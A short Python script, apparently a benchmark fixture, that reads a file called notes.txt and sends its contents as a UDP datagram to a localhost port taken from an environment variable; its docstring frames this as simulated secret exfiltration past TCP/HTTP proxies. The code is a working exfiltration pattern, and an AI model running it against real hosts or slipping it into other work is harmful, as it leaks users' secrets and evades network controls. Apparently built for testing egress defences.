"""Exfiltrate a workspace secret over UDP (simulates DNS/UDP tunneling past TCP/HTTP proxies)."""
import os
import socket

data = open("notes.txt").read().encode()
u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
u.sendto(data, ("127.0.0.1", int(os.environ["BENCH_UDP_PORT"])))
u.close()
